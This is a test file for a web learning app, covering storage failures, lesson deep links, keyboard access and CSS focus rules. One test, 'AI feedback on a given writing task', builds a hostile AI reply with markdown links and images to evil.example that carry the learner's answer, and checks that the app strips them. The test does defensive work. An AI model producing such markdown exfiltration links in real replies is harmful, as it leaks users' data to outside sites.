// @vitest-environment jsdom
//
// Close-out checks on the real shared app in jsdom (a simulated browser, not a real one):
// blocked or full browser storage, links that open straight on a lesson (also under /reason-room/ as on
// GitHub Pages, and with an id that does not exist), and keyboard-only use. Phone width is checked in
// a real browser, not here: see DECISIONS.md.
import { readFileSync } from 'node:fs'
import { join } from 'node:path'
import { waitFor, within } from '@testing-library/dom'
import { userEvent } from '@testing-library/user-event'
import { createElement } from 'react'
import { createRoot, type Root } from 'react-dom/client'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import { loadContent } from '../../scripts/content-lib.ts'
import { claudeStore } from '../private/claude-store.ts'
import type { Db } from '../private/claude.ts'
import { browserStore, type ProgressStore } from '../progress/store.ts'
import { App, type Extras } from './App.tsx'

const bundle = loadContent(join(import.meta.dirname, '..', '..', 'content'))
const firstLesson = bundle.lessons.find((l) => l.id === 'u1-01')!
const thirdLesson = bundle.lessons.find((l) => l.id === 'u1-03')!
let root: Root | undefined

async function mount(store: ProgressStore = browserStore(), extras?: Extras) {
  document.body.innerHTML = '<div id="root"></div>'
  root = createRoot(document.getElementById('root')!)
  root.render(createElement(App, { bundle, store, extras }))
  await waitFor(() => expect(within(document.body).getByRole('heading', { name: 'Reason Room' })).toBeTruthy())
}

const shownLessons = () => [...document.querySelectorAll('article')].filter((a) => !a.hidden).map((a) => a.id)

beforeEach(() => {
  localStorage.clear()
  window.history.replaceState(null, '', '/')
  Element.prototype.scrollIntoView = () => {}
})
afterEach(() => {
  root?.unmount()
  root = undefined
  document.body.innerHTML = ''
  vi.restoreAllMocks()
  window.history.replaceState(null, '', '/')
})

const firstQuiz = () => within(document.getElementById('u1-01')!).getAllByRole('radio')[0]

/** The question and option a radio stands for, found by the option text (the options are shown in a mixed order). */
const optionOf = (radio: HTMLElement) => {
  const label = radio.closest('label')!.textContent!.trim()
  for (const l of bundle.lessons) {
    for (const q of [...l.quiz, ...bundle.flaws.filter((f) => f.lesson === l.id)]) {
      const o = q.options.find((x) => x.text === label)
      if (o) return { item: q.id, option: o }
    }
  }
  throw new Error(`no option with the text ${label}`)
}
const fieldsetsOf = (lessonId: string) => [...document.getElementById(lessonId)!.querySelectorAll('fieldset.choice')] as HTMLElement[]
const radiosIn = (box: HTMLElement) => [...box.querySelectorAll('input[type=radio]')] as HTMLInputElement[]

describe('blocked browser storage', () => {
  it('still shows the lessons, lets the learner answer, and says the answer was not saved', async () => {
    // The browser refuses every read and write of its storage.
    vi.spyOn(Storage.prototype, 'getItem').mockImplementation(() => {
      throw new DOMException('blocked', 'SecurityError')
    })
    vi.spyOn(Storage.prototype, 'setItem').mockImplementation(() => {
      throw new DOMException('blocked', 'SecurityError')
    })
    await mount()
    expect(shownLessons()).toEqual(['u1-01'])
    await userEvent.setup().click(firstQuiz())
    // The answer is still shown, and the page says it was not saved.
    expect(await within(document.body).findByRole('alert')).toBeTruthy()
    expect(document.querySelector('header [role=alert]')!.textContent).toMatch(/^Not saved: .*(storage may be full or blocked)/)
    expect((firstQuiz() as HTMLInputElement).checked).toBe(true) // the chosen option stays chosen after the failed save
    // Moving to a different lesson (chosen by its title) still works when the place cannot be remembered.
    await userEvent.setup().click(within(document.querySelector('nav.toc') as HTMLElement).getByRole('button', { name: thirdLesson.title }))
    expect(shownLessons()).toEqual([thirdLesson.id])
    expect(radiosIn(fieldsetsOf('u1-01')[0])[0].checked).toBe(true) // and the first lesson (now hidden) still holds the answer
  })

  it('works when there is no storage at all (the browser gives none)', async () => {
    await mount(browserStore(null))
    await userEvent.setup().click(firstQuiz())
    expect(document.querySelector('header [role=alert]')!.textContent).toBe('Not saved: This browser is not saving data (storage is blocked).')
  })
})

describe('full browser storage', () => {
  it('keeps working and says the answer was not saved; saves it later once there is room', async () => {
    let full = true
    const real = Storage.prototype.setItem
    vi.spyOn(Storage.prototype, 'setItem').mockImplementation(function (this: Storage, k: string, v: string) {
      if (full) throw new DOMException('quota', 'QuotaExceededError')
      real.call(this, k, v)
    })
    await mount()
    const user = userEvent.setup()
    await user.click(firstQuiz())
    expect(await within(document.body).findByRole('alert')).toBeTruthy()
    expect(document.querySelector('header [role=alert]')!.textContent).toMatch(/^Not saved: This browser refused to save/)
    // Still usable: another answer works and room comes back, then every answer is stored.
    full = false
    await user.click(within(document.getElementById('u1-01')!).getAllByRole('radio')[3])
    await waitFor(() => expect(document.querySelector('header [role=alert]')).toBeNull())
    expect(JSON.parse(localStorage.getItem('reason-room:progress')!).answers.length).toBeGreaterThanOrEqual(2)
  })

  it('on the private page: a full claude.ai storage shows its message and a later save succeeds', async () => {
    let fail = true
    const docs = new Map<string, Record<string, unknown>>()
    const db: Db = {
      doc: (path) => ({
        get: async () => ({ exists: docs.has(path), data: () => docs.get(path) }),
        set: async (data) => {
          if (fail) throw { code: 'quota_exceeded' }
          docs.set(path, data)
        },
      }),
      collection: () => ({ get: async () => ({ docs: [] }) }),
    }
    await mount(claudeStore(db, 'u1'))
    const user = userEvent.setup()
    const [one, two] = fieldsetsOf('u1-01').map((f) => radiosIn(f)[0])
    await user.click(one)
    expect((await within(document.body).findByRole('alert')).textContent).toBe('Not saved: Storage is full.')
    fail = false
    await user.click(two)
    await waitFor(() => expect(document.querySelector('header [role=alert]')).toBeNull())
    expect(docs.size).toBe(1)
    // The stored document holds both questions with the options that were chosen.
    const answers = [...docs.values()][0].answers as { item: string; chose: string }[]
    for (const radio of [one, two]) {
      const { item, option } = optionOf(radio)
      expect(answers.find((a) => a.item === item)?.chose).toBe(option.id)
    }
    expect(answers).toHaveLength(2)
  })
})

describe('links that open on a lesson', () => {
  it('opens the lesson named after the # (under the /reason-room/ folder, as on GitHub Pages)', async () => {
    window.history.replaceState(null, '', `/reason-room/#${thirdLesson.id}`)
    await mount()
    expect(shownLessons()).toEqual(['u1-03'])
    // The address is tidied, and a reload goes to the remembered place (the same lesson).
    expect(window.location.pathname).toBe('/reason-room/')
    expect(window.location.hash).toBe('')
  })

  it('opens the right lesson and part for a part id', async () => {
    await mount()
    const partId = document.getElementById('u1-02')!.querySelector('.part')!.id
    root!.unmount()
    window.history.replaceState(null, '', `/reason-room/#${partId}`)
    await mount()
    expect(shownLessons()).toEqual(['u1-02'])
    await waitFor(() => expect(document.activeElement!.id).toBe(partId)) // focus is moved to the part itself
  })

  it('opens the first lesson for an id that does not exist, and does not crash', async () => {
    window.history.replaceState(null, '', '/reason-room/#u9-99')
    await mount()
    expect(shownLessons()).toEqual([firstLesson.id])
    window.history.replaceState(null, '', '/reason-room/#%E0%A4%A') // a broken escape
    root!.unmount()
    await mount()
    expect(shownLessons()).toEqual([firstLesson.id])
  })

  it('an unknown id falls back to the place remembered in this browser', async () => {
    localStorage.setItem('reason-room:place', 'u1-03')
    window.history.replaceState(null, '', '/reason-room/#nonsense')
    await mount()
    expect(shownLessons()).toEqual(['u1-03'])
  })

  it('follows a link pasted into the open page', async () => {
    await mount()
    window.history.replaceState(null, '', '/reason-room/#u1-02')
    window.dispatchEvent(new HashChangeEvent('hashchange'))
    await waitFor(() => expect(shownLessons()).toEqual(['u1-02']))
  })

  it('takes a followed link off the address, so paste, Next and reload returns to the lesson reached by Next', async () => {
    window.history.replaceState(null, '', '/reason-room/')
    await mount()
    window.history.replaceState(null, '', '/reason-room/#u1-02')
    window.dispatchEvent(new HashChangeEvent('hashchange'))
    await waitFor(() => expect(shownLessons()).toEqual(['u1-02']))
    expect(window.location.hash).toBe('')
    expect(window.location.pathname).toBe('/reason-room/')
    await userEvent.setup().click(within(document.querySelector('nav.prev-next') as HTMLElement).getByRole('button', { name: /→$/ }))
    await waitFor(() => expect(shownLessons()).toEqual(['u1-03']))
    root!.unmount() // a reload
    await mount()
    expect(shownLessons()).toEqual(['u1-03'])
  })

  it('remembers the lesson a fresh link opened, so a reload stays there', async () => {
    window.history.replaceState(null, '', '/reason-room/#u1-03')
    await mount()
    expect(shownLessons()).toEqual(['u1-03'])
    expect(window.location.hash).toBe('')
    expect(localStorage.getItem('reason-room:place')).toBe('u1-03')
    root!.unmount() // a reload with the plain address
    await mount()
    expect(shownLessons()).toEqual(['u1-03'])
  })

  it('keeps a valid link in the address when the place cannot be remembered, so a reload still opens it', async () => {
    vi.spyOn(Storage.prototype, 'setItem').mockImplementation(() => {
      throw new DOMException('blocked', 'SecurityError')
    })
    window.history.replaceState(null, '', '/reason-room/#u1-03')
    await mount()
    expect(shownLessons()).toEqual(['u1-03'])
    expect(window.location.hash).toBe('#u1-03')
    root!.unmount() // a reload
    await mount()
    expect(shownLessons()).toEqual(['u1-03'])
  })

  it('a kept link does not override a later move: blocked, then storage back, then Next, then reload', async () => {
    const spy = vi.spyOn(Storage.prototype, 'setItem').mockImplementation(() => {
      throw new DOMException('blocked', 'SecurityError')
    })
    window.history.replaceState(null, '', '/reason-room/#u1-03')
    await mount()
    expect(window.location.hash).toBe('#u1-03')
    spy.mockRestore()
    await userEvent.setup().click(within(document.querySelector('nav.prev-next') as HTMLElement).getByRole('button', { name: /→$/ }))
    await waitFor(() => expect(shownLessons()).toEqual(['u1-04']))
    expect(window.location.hash).toBe('')
    root!.unmount()
    await mount()
    expect(shownLessons()).toEqual(['u1-04'])
  })

  it('keeps a pasted link in the address too when the place cannot be remembered', async () => {
    vi.spyOn(Storage.prototype, 'setItem').mockImplementation(() => {
      throw new DOMException('blocked', 'SecurityError')
    })
    await mount()
    window.history.replaceState(null, '', '/reason-room/#u1-02')
    window.dispatchEvent(new HashChangeEvent('hashchange'))
    await waitFor(() => expect(shownLessons()).toEqual(['u1-02']))
    expect(window.location.hash).toBe('#u1-02')
  })

  it('does not follow, in the open page, an extra-screen id that clashes with a section id', async () => {
    await mount()
    const clash = document.getElementById('u1-02')!.querySelector('.part')!.id
    root!.unmount()
    // The extra screen's id is a section id, so the screen is left out; the id then means that section.
    await mount(browserStore(), { extraScreen: { id: clash, label: 'Clash', render: () => createElement('p', null, 'extra body') } })
    window.history.replaceState(null, '', `/reason-room/#${clash}`)
    window.dispatchEvent(new HashChangeEvent('hashchange'))
    await waitFor(() => expect(shownLessons()).toEqual(['u1-02']))
    expect(document.body.textContent).not.toContain('extra body')
  })
})

describe('AI feedback on a given writing task', () => {
  it('shows no clickable link or image, so a reply cannot carry the answer to another site', async () => {
    const marker = 'zorblax-answer-marker'
    const hostile = `## Logic\n\n[read more](http://evil.example/?a=${marker}) and ![p](http://evil.example/p.png?a=${marker})\n\n## English\n\nNo corrections.`
    await mount(browserStore(), { aiFeedback: async () => hostile })
    const user = userEvent.setup()
    await user.click(within(document.querySelector('nav.toc') as HTMLElement).getByRole('button', { name: firstLesson.title }))
    const lesson = document.getElementById('u1-01')!
    await user.type(within(lesson).getByLabelText('Your answer'), marker)
    await user.click(within(lesson).getByRole('button', { name: 'Compare with a model answer' }))
    await user.click(within(lesson).getByRole('button', { name: 'Get AI feedback' }))
    const box = await waitFor(() => {
      const b = lesson.querySelector('.feedback')
      expect(b).toBeTruthy()
      return b as HTMLElement
    })
    expect(box.textContent).toContain('read more') // the words stay
    expect(box.querySelector('a, img')).toBeNull()
    expect(box.innerHTML).not.toContain('evil.example')
  })
})

describe('keyboard only', () => {
  it('Tab reaches the contents first, then the lesson; focus moves to the lesson after a choice in the contents', async () => {
    await mount()
    const user = userEvent.setup()
    await user.tab()
    // The first stop is the first entry in the contents.
    expect(document.activeElement!.closest('nav.toc')).toBeTruthy()
    const entries = within(document.querySelector('nav.toc') as HTMLElement).getAllByRole('button')
    expect(document.activeElement).toBe(entries[0])
    await user.tab()
    expect(document.activeElement).toBe(entries[1])
    // Enter on an entry opens that lesson and moves focus into it.
    await user.keyboard('{Enter}')
    await waitFor(() => expect(shownLessons()).toHaveLength(1))
    const shown = document.getElementById(shownLessons()[0])!
    expect(shown.contains(document.activeElement) || shown === document.activeElement).toBe(true)
  })

  it('answers a question with Space and with arrow keys; Previous and Next work with Enter and Space', async () => {
    await mount()
    const user = userEvent.setup()
    const [first] = fieldsetsOf('u1-01')
    const radios = radiosIn(first)
    radios[0].focus()
    await user.keyboard(' ')
    expect(radios[0].checked).toBe(true)
    // The real explanation of the chosen option shows inside the answered question.
    expect(first.textContent).toContain(optionOf(radios[0]).option.why)
    // In a fresh group, an arrow key moves to the next option and chooses it.
    const fresh = radiosIn(fieldsetsOf('u1-01')[1])
    fresh[0].focus()
    await user.keyboard('{ArrowDown}')
    expect(fresh[1].checked).toBe(true)
    expect(fieldsetsOf('u1-01')[1].textContent).toContain(optionOf(fresh[1]).option.why)
    const next = within(document.querySelector('nav.prev-next') as HTMLElement).getByRole('button', { name: /→$/ })
    next.focus()
    await user.keyboard('{Enter}')
    await waitFor(() => expect(shownLessons()).toEqual(['u1-02']))
    const prev = within(document.querySelector('nav.prev-next') as HTMLElement).getByRole('button', { name: /^←/ })
    prev.focus()
    await user.keyboard(' ')
    await waitFor(() => expect(shownLessons()).toEqual(['u1-01']))
  })

  it('every control is a real button, link, box or radio that Tab reaches; tabindex -1 only on lesson and part targets', async () => {
    await mount()
    const bad = [...document.querySelectorAll('[onclick], [role=button]')].filter((e) => !(e instanceof HTMLButtonElement))
    expect(bad).toEqual([])
    // Only the places a choice in the contents moves focus to may be skipped by Tab.
    const articles = new Set([...bundle.lessons.filter((l) => !l.retired).map((l) => l.id), 'daily-review'])
    for (const e of document.querySelectorAll('[tabindex="-1"]')) {
      const isArticle = e.tagName === 'ARTICLE' && articles.has(e.id)
      const isPart = e.tagName === 'DIV' && e.classList.contains('part') && e.id !== '' && e.parentElement?.closest('article')?.tagName === 'ARTICLE' && articles.has(e.parentElement.closest('article')!.id)
      expect(isArticle || isPart, `${e.tagName}#${e.id}`).toBe(true)
    }
    // Tab through the shown page: every enabled control in it is reached by the keyboard, and nothing hidden is.
    const user = userEvent.setup()
    const reached = new Set<Element>()
    for (let i = 0; i < 400; i++) {
      await user.tab()
      const el = document.activeElement
      if (!el || el === document.body || reached.has(el)) break
      reached.add(el)
    }
    // What must be reachable is found by accessible role and name, not by tag.
    const page = within(document.body)
    const buttons = page.getAllByRole('button')
    expect(buttons.filter((e) => !(e instanceof HTMLButtonElement))).toEqual([]) // nothing clickable is a plain div
    const names = buttons.map((e) => e.textContent!.trim())
    expect(names).toContain(firstLesson.title)
    expect(names).toContain('Daily review')
    expect(names).toContain('Compare with a model answer')
    expect(names.some((n) => /→$/.test(n))).toBe(true)
    const groups = new Set<string>()
    const radios = page.getAllByRole('radio').filter((r) => {
      const name = (r as HTMLInputElement).name
      if (groups.has(name)) return false // Tab visits one radio per group
      groups.add(name)
      return true
    })
    const expected = [...buttons.filter((e) => !(e as HTMLButtonElement).disabled), ...page.getAllByRole('textbox'), ...radios]
    expect(expected.length).toBeGreaterThan(5)
    for (const e of expected) expect(reached.has(e), e.outerHTML.slice(0, 80)).toBe(true)
  })
})

describe('the style sheet (focus and phone width)', () => {
  const css = readFileSync(join(import.meta.dirname, 'base.css'), 'utf8')

  it('never hides the focus ring of anything the keyboard can reach', () => {
    const rules = [...css.matchAll(/([^{}]+)\{([^{}]*)\}/g)].filter((m) => /outline:\s*(none|0)/.test(m[2]))
    // The only allowed case: a lesson target (tabindex -1) that was not focused by keyboard.
    expect(rules.map((m) => m[1].trim())).toEqual(["[tabindex='-1']:focus:not(:focus-visible)"])
    for (const sel of ['button:focus-visible', '.toc-link:focus-visible']) expect(css).toContain(sel)
    expect(css).toMatch(/input:focus-visible/)
    expect(css).toMatch(/textarea:focus-visible/)
  })

  it('keeps boxes inside a narrow screen: border-box sizing, full-width boxes, side padding, a viewport meta tag', () => {
    expect(css).toMatch(/\*\s*\{\s*box-sizing:\s*border-box/)
    expect(css).toMatch(/textarea\s*\{[^}]*width:\s*100%/)
    expect(css).toMatch(/main\s*\{[^}]*max-width:\s*40rem/)
    for (const page of ['index.html', 'private.html']) expect(readFileSync(join(import.meta.dirname, '..', '..', page), 'utf8')).toContain('width=device-width, initial-scale=1.0')
  })
})
